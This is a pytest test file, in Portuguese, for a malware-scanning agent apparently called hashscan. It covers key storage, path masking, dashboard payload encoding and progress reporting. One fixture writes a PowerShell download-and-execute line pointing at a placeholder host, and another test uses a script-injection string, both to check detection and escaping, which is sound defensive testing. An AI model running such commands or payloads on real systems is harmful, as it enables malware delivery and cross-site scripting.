import json
import sys

import pytest

from hashscan import credentials
from hashscan.agent import core
from hashscan.feeds import get_auth_key
from hashscan.scanner import FileResult, ScanReport


def fake_report(n_flagged=2, home="/home/arthur"):
    r = ScanReport(root=f"{home}/Downloads")
    for i in range(n_flagged):
        r.files.append(FileResult(path=f"{home}/Downloads/s{i}.ps1", size=10, sha256="a" * 64,
                                  findings=[{"type": "yara", "rule": "x.Y", "severity": "high",
                                             "detail": "teste"}]))
    r.files.append(FileResult(path=f"{home}/Downloads/ok.txt", size=1, sha256="b" * 64))
    return r


# --- chave -------------------------------------------------------------------
def test_chave_salva_e_le():
    assert credentials.load_key() is None
    path = credentials.save_key("  minha-chave-123  ")
    assert credentials.load_key() == "minha-chave-123"
    if sys.platform == "win32":
        assert b"minha-chave-123" not in path.read_bytes()  # criptografada pela DPAPI
    else:
        assert oct(path.stat().st_mode)[-3:] == "600"
    credentials.delete_key()
    assert credentials.load_key() is None


def test_chave_vazia_recusada():
    with pytest.raises(ValueError):
        credentials.save_key("   ")


def test_ordem_da_chave(monkeypatch):
    credentials.save_key("salva")
    assert get_auth_key(None) == "salva"
    monkeypatch.setenv("ABUSECH_AUTH_KEY", "ambiente")
    assert get_auth_key(None) == "ambiente"
    assert get_auth_key("linha-de-comando") == "linha-de-comando"


# --- payload do painel -------------------------------------------------------
def test_mascara_pasta_do_usuario():
    assert core.mask_path("/home/arthur/Downloads/a.exe", "/home/arthur") == "~/Downloads/a.exe"
    assert core.mask_path(r"C:\Users\Arthur\x.ps1", r"c:\users\arthur") == r"~\x.ps1"
    assert core.mask_path("/tmp/a", "/home/arthur") == "/tmp/a"


def test_payload_so_leva_suspeitos_e_mascara(monkeypatch):
    monkeypatch.setattr(core.Path, "home", staticmethod(lambda: "/home/arthur"))
    p = core.build_payload(fake_report(), 1.234, host="PC")
    assert p["root"] == "~/Downloads"
    assert [f["path"] for f in p["flagged"]] == ["~/Downloads/s0.ps1", "~/Downloads/s1.ps1"]
    assert p["summary"]["scanned"] == 3 and p["truncated"] == 0
    assert "ok.txt" not in json.dumps(p)


def test_payload_limita_quantidade():
    p = core.build_payload(fake_report(5), 1, host="PC", limit=3)
    assert len(p["flagged"]) == 3 and p["truncated"] == 2


def test_codifica_e_decodifica():
    p = core.build_payload(fake_report(), 1, host="PC-ção")
    enc = core.encode_payload(p)
    assert set(enc) <= set("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_")
    assert core.decode_payload(enc) == p


def test_link_do_painel_e_limite(monkeypatch):
    cfg = {"panel_url": "https://painel.exemplo/#velho", "mask_paths": True}
    link = core.panel_link(fake_report(), 1, cfg)
    assert link.startswith("https://painel.exemplo/#r=")
    monkeypatch.setattr(core, "MAX_FRAGMENT", 10)
    assert core.panel_link(fake_report(), 1, cfg) is None


def test_launcher_escapa_html(tmp_path):
    url = "https://p.exemplo/#r=abc</script><script>alert(1)"
    html = core.write_launcher(url, tmp_path / "l.html").read_text(encoding="utf-8")
    assert "</script><script>alert" not in html
    assert "location.replace(" in html


def test_config_padrao_e_salva():
    cfg = core.load_config()
    assert cfg["panel_url"] == core.PANEL_URL and cfg["mask_paths"] is True
    cfg["last_folder"] = "/x"
    core.save_config(cfg)
    assert core.load_config()["last_folder"] == "/x"


def test_scan_do_agente_salva_relatorio(tmp_path):
    pasta = tmp_path / "p"
    pasta.mkdir()
    (pasta / "x.ps1").write_text("Invoke-WebRequest https://e.invalid/a -OutFile a.exe\nStart-Process a.exe")
    report, elapsed = core.run_scan(pasta)
    assert len(report.flagged) == 1
    path = core.save_report(report, elapsed)
    data = json.loads(path.read_text(encoding="utf-8"))
    assert data["summary"]["flagged"] == 1 and "generated_at" in data


def test_selftest_do_exe():
    pytest.importorskip("tkinter")
    from hashscan.agent.gui import selftest
    assert selftest() == 0


def test_janela_abre_e_fecha():
    tk = pytest.importorskip("tkinter")
    from hashscan.agent.gui import AgentApp
    credentials.save_key("x")  # não abre o diálogo da chave
    try:
        root = tk.Tk()
    except tk.TclError:
        pytest.skip("sem tela disponível")
    root.withdraw()
    app = AgentApp(root)
    assert "chave salva" in app.status.get()
    root.destroy()


def test_texto_de_progresso():
    st = {"listed_files": 3514, "listed_bytes": 83 * 1024**3, "done_files": 3500,
          "done_bytes": 60 * 1024**3, "listing_done": True,
          "in_flight": [("C:/x/disco.vhdx", 20 * 1024**3)], "in_flight_count": 14}
    t = core.progress_text(st, 125)
    assert t.startswith("02:05")
    assert "3500 de 3514 arquivos" in t and "72%" in t
    assert "disco.vhdx (20,0 GB)" in t
    st["listing_done"] = False
    assert "encontrados até agora" in core.progress_text(st, 1)


def test_resumo_dos_ignorados():
    r = ScanReport(root="/x", skipped=[{"path": "a", "reason": "só na nuvem (não baixado)"},
                                       {"path": "b", "reason": "só na nuvem (não baixado)"},
                                       {"path": "c", "reason": "sem acesso (Permission denied)"}])
    assert core.skipped_summary(r) == {"só na nuvem": 2, "sem acesso": 2 - 1}


def test_payload_leva_ignorados_mascarados(monkeypatch):
    monkeypatch.setattr(core.Path, "home", staticmethod(lambda: "/home/arthur"))
    r = fake_report(1)
    r.skipped = [{"path": f"/home/arthur/OneDrive/f{i}.docx", "reason": "só na nuvem (não baixado)"}
                 for i in range(150)] + [{"path": "/home/arthur/x", "reason": "sem acesso (Permission denied)"}]
    p = core.build_payload(r, 1, host="PC")
    assert p["skipped_by_reason"] == {"só na nuvem": 150, "sem acesso": 1}
    assert len(p["skipped"]) == core.MAX_SKIPPED_SAMPLE
    assert p["skipped"][0] == {"path": "~/OneDrive/f0.docx", "reason": "só na nuvem (não baixado)"}
